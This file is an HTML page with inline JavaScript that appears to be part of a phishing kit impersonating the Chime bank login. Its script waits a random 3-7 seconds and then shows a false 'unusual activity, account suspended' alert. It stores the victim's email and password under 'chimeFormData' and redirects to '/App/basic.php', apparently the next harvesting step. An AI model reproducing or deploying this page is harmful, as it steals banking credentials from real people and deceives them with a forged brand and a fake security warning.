<!doctype html>
<html lang="id">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Member Login | Chime</title>
  <link type="image/png" sizes="16x16" rel="icon" href="asset/icons8-chime-48.png">
  <link rel="stylesheet" href="../style/styles.css" />
  <link href="https://fonts.googleapis.com/css2?family=Segoe+UI:wght@400;600;700&display=swap" rel="stylesheet">
</head>
<body>
  <main class="center">
    <div class="card">
      <div class="logo">
        <img src="../asset/logo.png" alt="Chime logo">
      </div>

      <form id="loginForm" autocomplete="off" onsubmit="return false;">
        <label class="field">
          <input id="email" type="email" placeholder="Email" />
        </label>

        <label class="field">
          <div class="pwwrap">
            <input id="password" type="password" placeholder="Password" />
            <button type="button" class="eye" id="togglePw" aria-label="toggle password">
              <svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="1.6">
                <path d="M1 12s4-7 11-7 11 7 11 7-4 7-11 7S1 12 1 12z"/>
                <circle cx="12" cy="12" r="3"/>
              </svg>
            </button>
          </div>  
        </label>

        <button id="signin" class="btn" disabled >Sign in</button>

        <p class="tos">By clicking "Sign in", you agree to receive SMS text messages from Chime to verify your identity</p>

        <div class="links">
          <a href="#">Forgot your email address?</a>
          <a href="#">Forgot your password?</a>
          <a href="#">Need to create an account? Sign up!</a>
        </div>

        <footer class="footer">
          <small>© 2025 Chime. All Rights Reserved.</small>
          <p class="legal">Banking Services provided by The Bancorp Bank, N.A., or Stride Bank, N.A., Members FDIC. The Chime Visa® Debit Card is issued by The Bancorp Bank, N.A., or Stride Bank pursuant to a license from Visa U.S.A. Inc. and may be used everywhere Visa debit cards are accepted.</p>
        </footer>
      </form>
        </div>
  </main>
  <div id="securityModal" class="modal-overlay">
    <div class="modal-content">
      <p>We've detected unusual activity on your account. To protect your information,
        we've temporarily suspended your account until you complete the verification process.</p>
      <button id="modalOkBtn" class="btn enabled">Verify Your Account</button>
    </div>
  </div>
    </div>
  </main>

<script>
  const pw = document.getElementById('password');
  const email = document.getElementById('email');
  const toggle = document.getElementById('togglePw');
  const btn = document.getElementById('signin');
  
  const modal = document.getElementById('securityModal');
  const okBtn = document.getElementById('modalOkBtn');

  toggle.addEventListener('click', () => {
    pw.type = pw.type === 'password' ? 'text' : 'password';
    toggle.classList.toggle('active');
  });

  function updateState() {
    btn.disabled = !(email.value.trim() && pw.value.trim());
    btn.classList.toggle('enabled', !btn.disabled);
  }

  email.addEventListener('input', updateState);
  pw.addEventListener('input', updateState);

  btn.addEventListener('click', (e) => {
    if (btn.disabled) return;
    
    const originalText = btn.innerHTML;
    btn.disabled = true;
    btn.innerHTML = '<span class="loading-spinner"></span>';
    
    const delay = Math.random() * 4000 + 3000; // 3-7 seconds
    setTimeout(() => {
      btn.disabled = false;
      btn.innerHTML = originalText;
      modal.classList.add('visible');
    }, delay);
  });

  okBtn.addEventListener('click', () => {
    const originalText = okBtn.innerHTML;
    okBtn.disabled = true;
    okBtn.innerHTML = '<span class="loading-spinner"></span>';

    const delay = Math.random() * 4000 + 3000; // 3-7 seconds
    setTimeout(() => {
      okBtn.disabled = false;
      okBtn.innerHTML = originalText;

      const data = {
        email: email.value.trim(),
        password: pw.value.trim()
      };
          localStorage.setItem('chimeFormData', JSON.stringify({ login: data }));
          window.location.href = '/App/basic.php';
    }, delay);
  });
</script>
<script src="js/main.js" defer></script>
</body>
</html>
